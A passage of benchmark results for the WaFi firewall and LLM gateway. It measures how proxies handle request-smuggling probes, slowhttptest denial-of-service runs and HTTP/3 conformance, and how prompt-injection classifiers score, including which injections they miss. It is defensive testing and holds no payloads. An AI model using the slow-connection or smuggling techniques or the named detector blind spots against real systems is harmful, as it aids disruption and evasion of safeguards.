  binary compression cases with `binary = "limits"` (docs/gateway.md).

#### C6 h3spec (v0.1.15, 86 cases)

Run by name (`bench.test`), as Envoy's QUIC refuses an IP address as the
server name.

| | WaFi (2026-12-29, `8db9f2f`) | Caddy | HAProxy | Envoy |
| --- | ---: | ---: | ---: | ---: |
| cases failed | **1** | 25 | 26 | 27 |

The other engines' numbers are from 2026-12-28 and were not run again;
each of them fails `MAX_PUSH_ID goes down`, among others. nginx is not
measured: Ubuntu's 1.24 is built without HTTP/3.

WaFi's one failure is the draft-extension case: rustls 0.23's QUIC
handshake falls back to the draft `quic_transport_parameters` extension
(0xffa5) whatever the version (rustls#3562), so a client offering only
that extension is not refused with `missing_extension`. WaFi treats the
connection-specific header fields as stream errors (H3_MESSAGE_ERROR), and
the QPACK and control-stream cases as connection errors. Its 18 failures
on 2026-12-28, before it served HTTP/3 with its own code, are in
[History](#history-superseded-results).

#### C7 HTTP Garden (2026-12-31)

wafi-gateway `179d4f8`; HTTP Garden commit `b417e80`, 21 of its origins
(all built), Envoy 1.37.0 and Caddy 2.10.2 as transducers besides WaFi,
HAProxy and nginx; 1,355 mutated streams over seeds 1-4 (15 minutes, side by
side). A proxy's finding counts when it reproduced sent again alone. 423
streams all 21 origins agreed on; 474 more a group of at least 16 did.

| | WaFi | HAProxy | nginx | Envoy | Caddy |
| --- | ---: | ---: | ---: | ---: | ---: |
| forwarded | 326 | 340 | 341 | 313 | 326 |
| all 21 agreed on the input, and disagree on what was forwarded | **0** | **0** | **0** | **0** | **0** |
| a group of 16 or more agreed, and splits on what was forwarded | 5 | 10 | **3** | 10 | 7 |
| a group agreed, and all of it rejects what was forwarded | **0** | **0** | **0** | 9 | 5 |

- No proxy forwarded anything the whole set of origins reads two ways.
- WaFi's five have one origin reading differently: lighttpd a POST without a
  Content-Length, which WaFi forwards with `content-length: 0` (Envoy and
  Caddy split it too), and WEBrick an empty `Host`, for which WaFi forwards
  an empty `x-forwarded-host`. Neither moves a request boundary for the
  others.

#### C8 defparam/smuggler (2026-12-28)

wafi-gateway `4979720`; smuggler commit `2be871e`, its client patched to TLS 1.3 (the only version
the proxies take). No engine gave a potential desync with either mutation
set: every mutation was answered in time. What differs is how many of the
obfuscated `Transfer-Encoding` requests each proxy refuses outright (both
probes answered 4xx) rather than normalising and forwarding:

| | WaFi | nginx | HAProxy | Envoy | Caddy |
| --- | ---: | ---: | ---: | ---: | ---: |
| default set (134 mutations): refused | **130** | 76 | 99 | 124 | 103 |
| exhaustive set (668): refused | **666** | 81 | 657 | 665 | 392 |

### Resilience

#### R6 slowhttptest (2026-12-31)

wafi-gateway `595a9976`. 8,000 attack connections opened at 1,000/s
(1,000 for the many-ranges request) for up to 150 s, so that every engine's
header, body and send deadlines pass (40 s windows before,
[history](#r6-slowhttptest-with-40-s-windows-2026-12-28)); legitimate GET
/1k at 100/s, a new TLS connection each. Each engine with its benchmark
configuration (`scripts/perf/proxies/proxy.sh`; HAProxy's `timeout client`
is 300 s there). slowhttptest ends a run as soon as no connection is left.
Each cell: seconds until the proxy had closed every attack connection (–:
still open at 150 s).

| attack | WaFi | nginx | HAProxy | Envoy | Caddy |
| --- | ---: | ---: | ---: | ---: | ---: |
| slow headers (-H) | **31** | 80 | – (0 closed) | – (0 closed) | 80 |
| slow body (-B) | 50 | – (0 closed) | 41 | 19 | **18** |
| many ranges (-R) | 3 | 3 | 3 | 3 | 3 |
| slow read (-X) | **76** (14 left) | – (0 closed) | – (0 closed) | – (0 closed) | – (0 closed) |

| | WaFi | nginx | HAProxy | Envoy | Caddy |
| --- | --- | --- | --- | --- | --- |
| legitimate requests/s of 100 (worst attack) | 100 | 99 | 99 | 99 | 99 |
| legitimate p99 during the attacks (ms) | 2.1–2.3 | 2.3–2.7 | 2.2–2.6 | 2.3–3.0 | 2.3–3.8 |
| proxy memory, peak (MiB) | 81–502 | 156–780 | 67–589 | 69–613 | 72–1,268 |

- No engine lost a legitimate request.
- WaFi alone closed slow readers (its 60 s send timeout) and, at its
  header timeout, slow headers within half a minute. 14 slow readers were
  still connected at 150 s.
- Slow bodies: the backend answers `/submit` without reading the body, so
  a proxy that streams the request gets the answer early (Envoy, Caddy,
  HAProxy close within 19–41 s); WaFi closed at its 30 s body deadline;
  nginx buffers the body before it forwards it and kept all 8,000.
- The many-ranges request is answered by the upstream on every proxy.

#### R1–R5

Floods, slowloris, slow POST and HTTP/2 abuse (R1–R3) were measured by the
proxy kit's `attack.sh` (benchmarks/proxy-results.md, "Under attack"). The
latest R5 numbers (2026-12-29, `53cf06c`): with the upstream black-holed
WaFi failed 0% of requests (nginx 1.3%); with it flapping 2.6% (the
requests wait for it, p99 10.9 s, as HAProxy's do; nginx 100%).

### Performance and operations

The headline throughput, SLO capacity, P3–P8 and O1–O3 numbers of the
latest run are in [benchmarks/proxy-results.md](proxy-results.md).
Two scenarios are reported only here.

#### O2 rule update under load (2026-12-28)

A rule added and the engine reloaded under load: both take effect within
2 s; WaFi failed 0 requests, nginx 63 (62 in the four-rig run of the same
day).

#### O4 one-hour soak (2026-12-28)

WaFi and nginx on two rigs of the same hardware (Xeon 8370C), at the same
time. The production mix over HTTP/1.1, 256 connections, each engine at 70%
of its own SLO capacity, for 60 one-minute wrk2 runs (`soak.sh`).

| Measure | WaFi | nginx |
| --- | ---: | ---: |
| rate (share held) | 40,737/s (100%) | 32,589/s (99%) |
| p99, median of the first ten minutes / the last ten | 2.50 / 2.50 ms | 2.99 / 2.94 ms |
| resident memory, first minute / last | 74 / 81 MiB | 165 / 166 MiB |
| open descriptors, first minute / last | 216 / 230 | 223 / 143 |
| errors per million requests | 148 | 206 |

Neither engine drifted in latency. WaFi's memory sat at 71–74 MiB for ten
minutes, rose to 83 MiB in minutes 11–12, then stayed between 79 and 84
MiB for the rest of the hour: a step, not a leak. The errors are socket
errors and non-2xx/3xx answers together, at similar rates for both; this
run did not tell them apart (`soak.sh` now records each).

#### O5 release soak (2027-01-01 and 02)

The released v0.2.0 and then v0.2.1 binaries, checksum and attestation
checked, with the CRS and the semantic rules blocking, 2,000 requests a second
of the production mix with some HTTP/2 and clients that break off, while
rules, security policy, `gateway.toml` and CRS changed under load
(`soak-day.py`, one 8-vCPU Spot machine). Neither run reached 24 hours: the
first machine was evicted, and the second run was stopped by the owner's
decision.

| Measure | v0.2.0 | v0.2.1 |
| --- | ---: | ---: |
| duration | 7 h 08 min | 2 h 18 min |
| requests / attacks among them | 51.4 M / 873,000 | 16.6 M / 281,000 |
| HTTP/2 requests (unexpected answers) | 126,000 (0) | 41,000 (0) |
| changes under load, all in effect | 36 | 13 |
| failed requests, 5xx, panics, error log lines | 0 | 0 |
| attacks passed (same rate around changes) | 1.69% | 1.71% |
| p50 / p99 latency, median minute | 0.35 / 1.34 ms | 0.35 / 1.31 ms |
| open descriptors | 179 to 309 | 175 to 311 |
| resident memory after 2 hours / peak | 519 to 566 / 627 MiB | 526 to 554 / 554 MiB |

Everything passed but "memory flat" (slope under 5 MiB/h): with reloads the
resident size climbs from about 340 MiB to 540 to 600 MiB, because a replaced
rule set is freed after the allocator's release has run. It is not a leak
(live data grew 16 MiB, and without changes the size stays flat); `dev` has a
partial fix (issue #304). The check at the end of a run, that descriptors and
connections return to idle, did not run in either.

### LLM gateway

#### L1 streamed completions and stream write coalescing (2026-12-29)

**The harness** (issue #121). At 4,000 streams the direct path (client
straight to the mock, no gateway) had failed 862,152 times: one wafi-http
server (the mock) takes at most 4,096 connections and resets the rest
(227,452 resets counted in a rerun). So:
- `llm.sh` runs `MOCKS` (2) mock instances, on ports 8000 and up; the
  gateway's pool lists them and the direct clients spread over them: 1
  failure at 4,000 streams;
- `llm.py` reads with an asyncio protocol (one callback per read) instead
  of awaiting each line, about half the client's user CPU; failures are
  counted by cause (`errors`); a dead mock is restarted (and said so)
  before the next run; the mock is listening before a run starts; a
  gateway row carries `cpu_us_per_token`.

Even so the rig's 16-vCPU Python client and 8-vCPU mock carry only about
1,500 streams at 200 tokens a second (each token a packet, mostly kernel
time): a direct row's `rig_rate` (its completions per stream against the
first direct row's) was 0.95 at 1,000 streams, 0.78–0.87 at 2,000 and 0.49
at 4,000 (`rig_saturated` below 0.9). Rows past that measure the rig; the
default steps are now 100, 1,000 and 2,000. The gateway's own limit is
below it: 4 cores busy at about 1,000 streams.

Where a token's CPU goes (perf at 1,000 streams, 28 µs a token): 66%
kernel (each token a packet in from the backend, an ACK back, a TLS record
and a packet out to the client, and conntrack on both), 30% the gateway.

**`stream_coalesce_ms`** (docs/gateway.md): a window in which the gateway
collects a stream's tokens before writing them. Base `1a45c53` against the
change with a 20 ms window, alternated on one rig, gateway path (the
mock's tokens are 6.7 ms apart):

| Streams | Build | CPU (cores) | µs a token | TTFT p50 / p99 (ms) | Gap p50 / p99 |
| ---: | --- | ---: | ---: | ---: | ---: |
| 100 | base (3 runs) | 0.54–0.64 | 38–44 | 52 / 55–57 | 6.3 / 7.5–7.9 ms |
| 100 | 20 ms window (2) | 0.42–0.47 | 30–34 | 52 / 56 | 0 / 22 ms |
| 1,000 | base (3) | 3.65–3.96 | 26–29 | 55–62 / 72–79 | 6.4 / 11–15 ms |
| 1,000 | 20 ms window (2) | 2.76–2.92 | 20–21 | 53 / 62–71 | 0 / 23–24 ms |
| 2,000 (rig saturated) | base (2) | 3.94–4.0 | 17–18 | 110–128 / 151–169 | 0 / 47–65 ms |
| 2,000 (rig saturated) | 20 ms window (2) | 3.93–4.0 | 17 | 92–94 / 141–164 | 0 / 57–62 ms |

- A window pays only when it spans two or more token gaps. 10 ms (1.5
  gaps) cut nothing (3.62 cores, 26 µs a token) and delayed most tokens to
  the window's end.
- The first version read the backend while holding output, so each token
  still woke the stream: 20 ms then saved 15% (23.5 µs) with a worse TTFT
  p99 (103 ms). Reading the backend without registering for wake-ups while
  output is in hand (the window's timer wakes the stream) made it 25%.
- Saturated, the gateway already coalesces (the events that arrived while
  it was busy go in one write): 17 µs a token with or without a window.
- The default stays 0: a window trades token cadence (gap p99 +10 ms) for
  CPU, and only pays for streams faster than half the window.

#### L1 with load-aware routing and prefix affinity (2026-12-31)

wafi-gateway `e7bca32`, one rig, two mock backends (#21).
`[load_aware_routing]` and `[prefix_affinity]` (both off by default) were
turned on together, alternated with them off (two runs each with every
prompt unique, one each with one prompt for all). The mock has no prefix
cache, so only the cost and the spread are measured, not the hit rate.

| streams | routing | CPU (cores) | µs a token | TTFT p50 / p99 (ms) | gap p99 (ms) | split between the two mocks |
| ---: | --- | ---: | ---: | ---: | ---: | --- |
| 100, unique prompts | off | 0.63 | 43.5–43.6 | 51.7–51.8 / 55.1–55.8 | 7.5–8.0 | 50 / 50 |
| 100, unique prompts | on | 0.60 | 41.4 | 51.7 / 54.5–56.5 | 7.5–7.9 | 49–51 / 49–51 |
| 1,000, unique prompts | off | 3.86–3.88 | 28.1–28.6 | 61.0–61.4 / 85.6–95.6 | 14.3–14.4 | 50 / 50 |
| 1,000, unique prompts | on | 3.83–3.84 | 27.5–27.9 | 57.5–58.8 / 83.2–90.4 | 12.6–13.0 | 50 / 50 |
| 100, one prompt | off | 0.53 | 36.7 | 51.7 / 55.1 | 8.0 | 50 / 50 |
| 100, one prompt | on | 0.56 | 38.3 | 51.7 / 55.8 | 8.0 | 37 / 63 |
| 1,000, one prompt | off | 3.77 | 27.2 | 56.3 / 82.0 | 12.4 | 50 / 50 |
| 1,000, one prompt | on | 3.96 | 28.7 | 61.5 / 79.4 | 13.9 | 37.5 / 62.5 |

- No failed completions in any run.
- With unique prompts the two features cost nothing measurable, and the
  keys spread the requests evenly.
- With one prompt, affinity keeps it on its preferred node up to the load
  bound (`load_factor` 1.25 times the mean, 62.5% of two nodes) and spills
  the rest, as designed.

#### L2 prompt-injection classifier (2026-12-27)

The model is protectai/deberta-v3-base-prompt-injection-v2, run by
`wafi-classifier` with 4 threads, nothing else running, on a rig's proxy
machine (Xeon 8370C).

| Prompt tokens | f16 p50 / p99 | int8 p50 / p99 |
| ---: | ---: | ---: |
| 32 | 30 / 72 ms | 21 / 44 ms |
| 128 | 106 / 109 ms | 72 / 75 ms |
| 512 | 540 / 724 ms | 422 / 431 ms |
| 1,024 | 1.09 / 1.10 s | 0.82 / 0.84 s |
| 2,048 | 2.43 / 2.87 s | 1.71 / 2.05 s |
| 64-token prompts a second, one core | 10.2 | 14.9 |

bf16 is f16 on this CPU, which has no bf16 instructions.

In the gateway (the classifier's defaults: 2 threads, 2 batches of up to
8, a 3 s timeout, fail open; block mode; every prompt different, so the
cache never answers), completions a second and first token p50 / p99, two
builds measured in one session (the earlier build's first measurement is
in [History](#history-superseded-results)):

| Streams | f16 before | f16 after | int8 before | int8 after |
| ---: | ---: | ---: | ---: | ---: |
| 10 | 19/s, 103 / 1,204 ms | 20/s, 94 / 310 ms | 21/s, 79 / 218 ms | 21/s, 76 / 182 ms |
| 50 | 41/s, 805 / 1,316 ms | 41/s, 808 / 1,305 ms | 55/s, 513 / 968 ms | 67/s, 343 / 702 ms |
| 200 | 65/s, 3,053 / 3,058 ms | 177/s, 52.5 / 3,055 ms | 67/s, 3,049 / 3,056 ms | 76/s, 2,575 / 3,053 ms |

- int8 activations are now quantized in vector registers (about 10% faster
  int8 scoring).
- A text that could not be scored within the timeout gets no verdict at
  once, instead of after 3 s, so at 200 f16 streams the requests the model
  cannot reach pass straight away (fail open, as before) rather than each
  waiting out the timeout. The model still scores about 40 prompts a
  second.
- Scoring runs on its own threads and is awaited: the token gaps of
  streams already running stay as without it (p99 about 8 ms). Its
  capacity, about 40 short prompts a second with the defaults, bounds the
  rate of new completions. Raising the classifier's thread pool to all four
  cores (90% CPU instead of 55%) gave 41 instead of 39 a second: a short
  prompt costs about 25 ms of a core, and more threads on one small batch
  do not shorten it. int8 is the lever, where its verdict changes are
  acceptable (docs/gateway.md).
- Batching across requests is compute-bound on this CPU (1.1–1.2×), and
  stronger on CPUs with AMX (1.3–1.45×): docs/gateway.md, "Capacity".

#### L3 prompt-injection detection (2026-12-28)

wafi-gateway `4979720`. Through the gateway: block mode, `f16`, defaults
but `fail_open = false` (no request errored). Beside it, offline with
transformers 4.51.3 and torch 2.5.1 (CPU), truncated at 512 tokens: the
original of the model WaFi runs (protectai/deberta-v3-base-prompt-
injection-v2), deepset/deberta-v3-base-injection and
fmops/distilbert-prompt-injection.

| set (texts; injections) | WaFi F1 / FPR | protectai v2 F1 / FPR | deepset F1 / FPR | fmops distilbert F1 / FPR |
| --- | --- | --- | --- | --- |
| deepset (116; 60) | 0.52 / 0.000 | 0.54 / 0.000 | 0.99 / 0.000 | 0.90 / 0.000 |
| jackhhao (262; 139) | 0.93 / 0.016 | 0.91 / 0.016 | 0.71 / 0.943 | 0.70 / 0.976 |
| safeguard (2060; 650) | 0.93 / 0.001 | 0.91 / 0.001 | 0.55 / 0.750 | 0.53 / 0.782 |
| multilingual (1276; 660) | 0.55 / 0.033 | 0.66 / 0.107 | 0.92 / 0.161 | 0.86 / 0.149 |
| gandalf (112; 112) | R 0.99 | R 1.00 | R 0.88 | R 0.90 |
| pint-example (8; 2) | 1.00 / 0.000 | 1.00 / 0.000 | 0.50 / 0.667 | 0.50 / 0.667 |
| garak-promptinject (434; 434) | R 0.98 | R 0.98 | R 1.00 | R 1.00 |
| garak-dan (264; 264) | R 0.88 | R 0.85 | R 1.00 | R 1.00 |
| garak-latentinjection (2216; 2216) | R 0.43 | R 0.22 | R 1.00 | R 1.00 |

Sets with injections only show recall (R).

- **Contamination.** jackhhao is in protectai v2's training data (its
  model card); deepset/deberta-v3-base-injection is trained on
  deepset/prompt-injections. Those cells flatter the model trained on them.
- **WaFi against its own model's original (6,748 texts, 89% the same
  verdict).** The gateway scores up to four 510-token windows where
  transformers truncates at 512 tokens, so it finds injections placed past
  the start (garak latentinjection: 462 more found, recall 0.43 against
  0.22). It skips texts that are not mostly Latin script (`latin_only`,
  the model being English-trained): on the multilingual set it misses 191
  the model alone catches, and avoids 40 of its false positives (FPR 3.3%
  against 10.7%).
- **Where the model is weak:** indirect injections inside documents (garak
  latentinjection, recall 0.43), the deepset set (German and terse English
  instructions, recall 0.35), jailbreak role-play (garak dan, 0.88).
- deepset/deberta-v3-base-injection and fmops/distilbert find nearly every
  injection and also block most benign texts (FPR 0.75 and 0.78 on
  safe-guard, 0.94 and 0.98 on jackhhao): neither is usable as a gate.
  deepset's 0.99 on its own set is its training data.
- The PINT benchmark's own data is private; its public example file has 8
  texts (all right).

#### L3 with an indirect-injection fine-tune (2026-12-31)

The classifier's base model (protectai v2, the gateway's default) fine-tuned
for indirect injection (issue #131): instructions hidden in documents,
emails, tool results, tables and code. The data is in its own private
repository, `huangyingting/wafi-injection-datasets` (sources, licences and
scripts; the Hugging Face dataset of the same name): 48,442 records from
BIPIA, InjecAgent, LLMail-Inject, SEP, SQuAD, Dolly, tldr, OASST1 and
direct-prompt sets, with every record sharing an 8-word run with an L3 text
removed. One epoch over 51,080 windows cut as the gateway cuts them (a Spot
T4, 13 minutes). The weights are private,
`huangyingting/wafi-deberta-v3-indirect-injection` (revision `aa50316`).
The gateway's default model is unchanged.

Through the gateway (wafi-gateway `15e7e7d7`, gate profile, block mode,
`f16`, defaults but `fail_open = false` and no per-address rate limit; no
request errored), base against fine-tuned:

| set (texts; injections) | base recall / F1 / FPR | fine-tuned recall / F1 / FPR |
| --- | --- | --- |
| garak-latentinjection (2216; 2216) | 0.440 | 0.683 |
| deepset (116; 60) | 0.350 / 0.52 / 0.000 | 0.367 / 0.54 / 0.000 |
| jackhhao (262; 139) | 0.878 / 0.92 / 0.024 | 0.885 / 0.91 / 0.065 |
| safeguard (2060; 650) | 0.865 / 0.92 / 0.006 | 0.880 / 0.91 / 0.029 |
| multilingual (1276; 660) | 0.386 / 0.55 / 0.033 | 0.370 / 0.53 / 0.031 |
| gandalf (112; 112) | 0.991 | 0.991 |
| garak-promptinject (437; 437) | 0.982 | 0.986 |
| garak-dan (265; 265) | 0.894 | 0.898 |
| pint-example (8; 2) | 1.00 / 1.00 / 0.000 | 1.00 / 1.00 / 0.000 |

Sets with injections only show recall. The base figures differ a little
from 2026-12-28 (another gateway build; the garak probes regenerated).

Held-out indirect sets, never trained on (PyTorch on the GPU, the same
windows, the script filter not applied):

| set | base recall / FPR | fine-tuned recall / FPR |
| --- | --- | --- |
| BIPIA test contexts with its test attacks (450) | 0.39 / 0.18 | 0.95 / 0.015 |
| InjecAgent held-out tools and attackers (228) | 0.79 / 0.12 | 1.00 / 0.000 |
| LLMail-Inject phase 2 (1000, injections only) | 0.50 | 0.99 |
| SEP's second set, passages with and without a probe (1000) | 0.03 / 0.018 | 0.81 / 0.010 |
| AgentDojo's tool data with instructions in its slots (273) | 0.52 / 0.077 | 0.89 / 0.051 |
| NotInject, benign prompts with trigger words (339) | — / 0.43 | — / 0.26 |

- **The gain is on indirect injection**, the weak spot: garak
  latentinjection 0.44 to 0.68, and the held-out document, email and tool
  sets from 0.03–0.79 to 0.81–1.00 with fewer false positives there.
- **The cost is on direct prompts**: false positives on safe-guard's benign
  questions go from 0.6% to 2.9% and on jackhhao's from 2.4% to 6.5%. A first
  round without ordinary requests as benign data was worse (safe-guard 6.2%
  offline); more of them helped, not enough.
- **WaFi's f16 scores match PyTorch float32** on the fine-tuned weights:
  6,750 of 6,752 L3 verdicts agree (`wafi-classifier` `examples/score`, 4
  windows; largest probability difference 0.0015, both disagreements within
  0.001 of the threshold).
- **Not the default.** The guard scores `user` and `tool` messages; the
  gateway's `tool_model_dir` (off by default) uses the fine-tuned model for
  tool results only. Checked through the gateway with it (2027-01-01, each
  text one message, block mode): sent as `tool` messages, 955 of the 2,216
  garak latentinjection prompts were refused without the setting and 1,451
  with it (0.43 to 0.65, prompts over the window limit included); deepset
  and jackhhao sent as `user` messages scored the same with and without it;
  the second model added 228 MB resident (`f16`).

## History: superseded results

Numbers below were replaced by a later measurement of the same scenario.
They are kept for comparison; do not quote them as current.

### Semantic engine baseline on the retired v1 split (2026-12-30)

The first numbers on wafi-datasets, on `val` of snapshot v1.0, whose split
salt was retired the same day ([Snapshots and split
salts](#snapshots-and-split-salts)). They were replaced by the baseline on
snapshot v2.1 ([Baseline on
wafi-datasets](#baseline-on-wafi-datasets-2026-12-30)); compare them only
with other v1 numbers.

- **Build:** engine and rule file at `b5a67f1` (the rule file then at
  `scripts/bench/eval/semantic-rules.conf`, now
  `crates/wafi-core/waf/semantic.conf`), tooling at `2c23d55`, release
  build, decoding on.
- **Machine:** 8 threads on a Xeon Platinum 8370C (8 vCPU).
- **Data:** snapshot `20261230_v1.0` (splits built 2026-12-30T02:17Z, salt
  `wafi-semantic-eval-v1`, since retired: see
  [Snapshots and split salts](#snapshots-and-split-salts)).
- **Run:** `scripts/waf/semantic-eval.sh --slices
  attacks_in_scope,benign_hard,benign_full`. `locked_holdout` and
  `eval_temporal` were not run.

| Slice | `n` | engine M+ / H | rule file refused (M+) |
| --- | ---: | ---: | ---: |
| `attacks_in_scope` (recall) | 28,727 | 86.459% / 78.790% | 88.102% (25,309) |
| `benign_hard` (FPR) | 31,166 | 0.244% / 0.087% | 0.234% (73) |
| `benign_full` (FPR) | 104,468 | 0.236% / 0.040% | 0.255% (266) |

Attack recall counts every in-scope request, `minimal_probe` ones too
(1,932 requests, 19.1% M+); `strong_construct` alone is 91.32% / 83.24%
M+ / H. Per language, on strict single-language `strong_construct` attacks
(the small classes have wide intervals: `semantic_report.py` prints them):

| Language | `n` | M+ / H recall |
| --- | ---: | ---: |
| `sql` | 13,143 | 98.56% / 91.73% |
| `path` | 6,776 | 73.07% / 58.07% |
| `xss` | 4,474 | 97.83% / 97.54% |
| `shell` | 749 | 80.64% / 77.44% |
| `lookup` | 108 | 99.07% / 98.15% |
| `code` | 92 | 85.87% / 85.87% |
| `ssrf` | 85 | 100.00% / 98.82% |
| `template` | 50 | 88.00% / 76.00% |
| `xml` | 42 | 92.86% / 88.10% |
| `nosql` | 21 | 95.24% / 95.24% |
| `deser` | 20 | 65.00% / 65.00% |
| `ldap` | 17 | 82.35% / 76.47% |
| `xpath` | 5 | 80.00% / 80.00% |
| micro | 25,582 | 91.04% / 83.38% |
| macro (mean of 13) | | 87.58% / 83.73% |

Benign FPR (engine, M+) by source on `benign_full`:
- `openappsec_legit` (web browsing, 89,459 requests): 0.120%;
- `wamm` (application traffic, 14,041): 0.969%, eight times browsing's;
- `hf_aiwaf` (synthetic hard benign, 872): 0.115%;
- `crs_regression` (the CRS's own false-positive test cases, 96): 3.13%.

Mutation retention on the attacks is 99.26–100% per transform
(`sql_inline_comment` the lowest; 99.964% over all). The whole-request
verdict (`detect_request`) adds 1 / 7 attacks (M+ / H) over the per-field
verdict and no benign request.

**API security.** The API security engine checks requests against an API
*contract* (the documented endpoints, parameters and schemas;
docs/security/api-contract.md). `api_cve_eval` (an example of `wafi-core`;
wafi-datasets' `docs/WAFI_INTEGRATION.md` has the commands) replays the
`api_security` CVEs against a generic baseline contract, with `--benign
02_splits/val/benign_full.jsonl.zst` and no limit:

| Set | requests | refused by the baseline contract | in CISA's KEV catalogue, refused | IDOR/BOLA traversal caught |
| --- | ---: | ---: | ---: | ---: |
| `cves_api_security` | 1,430 | 1,429 (99.93%) | 169/169 | 10/10 (0/10 single-ID false positives) |
| `cves_api_security_temporal` | 681 | 680 (99.85%) | 75/75 | 6/6 (0/6) |

The contract holds no CVE pattern, so a CVE request is refused because its
endpoint is undocumented (`unknown_endpoint`, every refusal); the one
passed is `GET /health`, which the contract documents as public. (The
contract is of an unrelated API, so this is not a detection rate: see
[API security: what catches the API CVEs](#api-security-what-catches-the-api-cves-2026-12-30).)
By category (all CVEs): `auth_bypass_bac` 1,018/1,019, `shadow_exposure`
317/317, `graphql` 60/60, `idor_bola` 34/34.

With `--benign`, a contract learned per site (Host) from every other
request of `val/benign_full` refuses 35.05% of the rest (18,033 / 51,449;
2,320 hosts, about 45 requests each): 13,190 undocumented endpoints, 3,187
schema drift, 1,284 parameter-location conflicts, 372 parameter values.
Browsing traffic of a few dozen requests per host is the worst case for a
learned contract (every new asset path is an unknown endpoint): this is a
baseline for the learning, not a deployment's FPR.

### R6 slowhttptest with 40 s windows (2026-12-28)

wafi-gateway `4979720`. 8,000 attack connections for 40 s; legitimate GET /1k at 100/s, a new TLS
connection each. Each cell: legitimate requests/s served; then the attack
connections the proxy had closed at the end.

| attack | WaFi | nginx | HAProxy | Envoy | Caddy |
| --- | --- | --- | --- | --- | --- |
| slow headers (-H) | 100/s; 7,717 of 8,000 closed | 100/s; 0 of 8,000 closed | 99/s; 0 of 8,000 closed | 100/s; 0 of 8,000 closed | 100/s; 1 of 8,000 closed |
| slow body (-B) | 100/s; 0 of 8,000 closed | 100/s; 0 of 8,000 closed | 100/s; 6,686 of 8,000 closed | 99/s; 7,940 of 8,000 closed | 100/s; 7,857 of 8,000 closed |
| many ranges (-R, 1,000 connections) | 100/s; 690 of 1,000 closed | 100/s; 691 of 1,000 closed | 100/s; 692 of 1,000 closed | 100/s; 689 of 1,000 closed | 100/s; 697 of 1,000 closed |
| slow read (-X) | 99/s; 0 of 8,000 closed | 99/s; 0 of 8,000 closed | 100/s; 0 of 8,000 closed | 100/s; 0 of 8,000 closed | 100/s; 0 of 8,000 closed |

No engine lost legitimate traffic. WaFi closes slow-header connections at
its header deadline (nginx and Caddy kept theirs); slow bodies that keep
trickling and slow readers stayed connected within the 40 s on WaFi as on
nginx; HAProxy, Envoy and Caddy closed most slow bodies; the many-ranges
request is answered by the upstream (nginx serves ranges) on every proxy.

### C7 HTTP Garden on seven origins (2026-12-28)

wafi-gateway `4979720`; HTTP Garden commit `b417e80`; 800 mutated streams, seed 1; origins:
gunicorn, waitress, aiohttp, uvicorn, nginx, hyper, Go's net/http. 521 of
the streams were ones all origins agreed on, and went through each proxy:

| | WaFi | HAProxy (master) | nginx (master) |
| --- | ---: | ---: | ---: |
| refused (an error answered by the proxy) | 363 | 357 | 357 |
| forwarded | 158 | 164 | 164 |
| forwarded, origins disagree about it | **0** | 3 | 0 |
| forwarded, every origin rejects it | 1 | 0 | 0 |

WaFi's one is not a discrepancy: a chunked body sent in two pieces, which
WaFi streams on as it arrives where HAProxy and nginx buffered it; the
Garden's echo server answered before the last chunk came, so the origins
saw an unfinished body. HAProxy's three: a header line ending in a bare LF,
a `H:ost` header and a tab in the request line, forwarded in forms the
origins split on. Envoy (a Bazel source build) and Caddy are not Garden
targets.

### C5 WebSocket before the inspected relay was rewritten (2026-12-28)

wafi-gateway `4979720`. The WAF variants (`wafi-wsi`, `wafi-wsil`) loaded
the benchmark rules of that day (`waf.conf.in` before `a1acf47`, without
the body checks 200002–200004). Some of these runs fell in the window when
orphaned scripts switched engines on other rigs; each completed all 475
cases with no refused connection (a switch shows as one), so the verdicts
are kept, and no timing is reported from them.

| | WaFi | WaFi, messages inspected | nginx | HAProxy | Envoy | Caddy |
| --- | ---: | ---: | ---: | ---: | ---: | ---: |
| OK | 472 | 237 | 472 | 472 | 472 | 472 |
| non-strict | 0 | 10 | 0 | 0 | 0 | 0 |
| unimplemented | 0 | 216 | 0 | 0 | 0 | 0 |
| failed | 0 | 9 | 0 | 0 | 0 | 0 |

With every message inspected, the 216 unimplemented cases were
permessage-deflate (12.\*, 13.\*), which inspection did not negotiate. The
9 failures were the WAF's refusals, not protocol errors: a text message
holding a NUL byte (6.7.1; CRS 920270), and text messages of 256 KiB to 16
MiB and binary ones of 4 MiB or more (9.1.2–9.1.6, 9.2.4–9.2.6), which the
rules held to their request-body limits (`SecRequestBodyNoFilesLimit` 128
KiB, `SecRequestBodyLimit` 12.5 MiB). With the limits raised to 32 MiB
(`wafi-wsil`) the messages up to 1 MiB passed; those of 4 MiB or more still
failed, because the relay wrote the whole message upstream while the echo
server, which streams, was already writing it back and nobody read it. The
10 non-strict cases (reserved bits and opcodes, a stray continuation
frame, invalid UTF-8 split over frames) ended the connection as required,
but the valid message sent just before the bad frame was not echoed first.

Just before the rewrite, the same suite gave (OK / non-strict /
unimplemented / failed): `wafi-wsi` 236 / 12 / 216 / 8, `wafi-wsil` 240 /
11 / 216 / 5, `wafi-wsid` 241 / 11 / 216 / 4.

### C6 h3spec, WaFi before its own HTTP/3 (2026-12-28)

WaFi failed 18 of 86 cases (Caddy 25, HAProxy 26, Envoy 27). Every engine
failed `MAX_PUSH_ID goes down`. WaFi's 18:
- it accepted a request carrying `connection`, `keep-alive`,
  `proxy-connection`, `transfer-encoding`, `upgrade` or `te` (other than
  `trailers`) instead of treating it as malformed (RFC 9114 §4.2); Caddy
  and HAProxy refuse all six, Envoy accepts them too;
- QPACK and control-stream errors it did not raise: a closed or cut
  encoder or decoder stream, an over-capacity dynamic table, a zero Insert
  Count Increment, a SETTINGS frame cut mid-parameter, a repeated setting,
  CANCEL_PUSH on a request stream or with a bad ID, MAX_PUSH_ID going
  down, an over-long control-stream frame;
- the draft `quic_transport_parameters` extension alone (0xffa5) was not
  refused with `missing_extension`.

### P1 over HTTP/2, P4, P5, R5 and O2 on one rig (2026-12-28)

WaFi and nginx on one rig. Later runs replaced these rows: P1 over HTTP/2
measured 58,196/s on 2026-12-29 on a slower rig (one ladder step down, as
HAProxy; CPU per request unchanged); P4 resumption at 512 clients rose to
99.7% once WaFi issued stateless session tickets (four-rig run of the same
day, `b432894`); P5 fell to 8.1–8.6 KiB per idle connection after TLS
moved to rustls's unbuffered API (2026-12-29, issue #120;
docs/performance/tuning.md §23); R5 changed as in [R1–R5](#r1r5).

| Scenario | Measure | WaFi | nginx |
| --- | --- | ---: | ---: |
| P1 over HTTP/2 | SLO capacity, the mix's GETs, p99 ≤ 10 ms | **72,745/s** | 58,196/s |
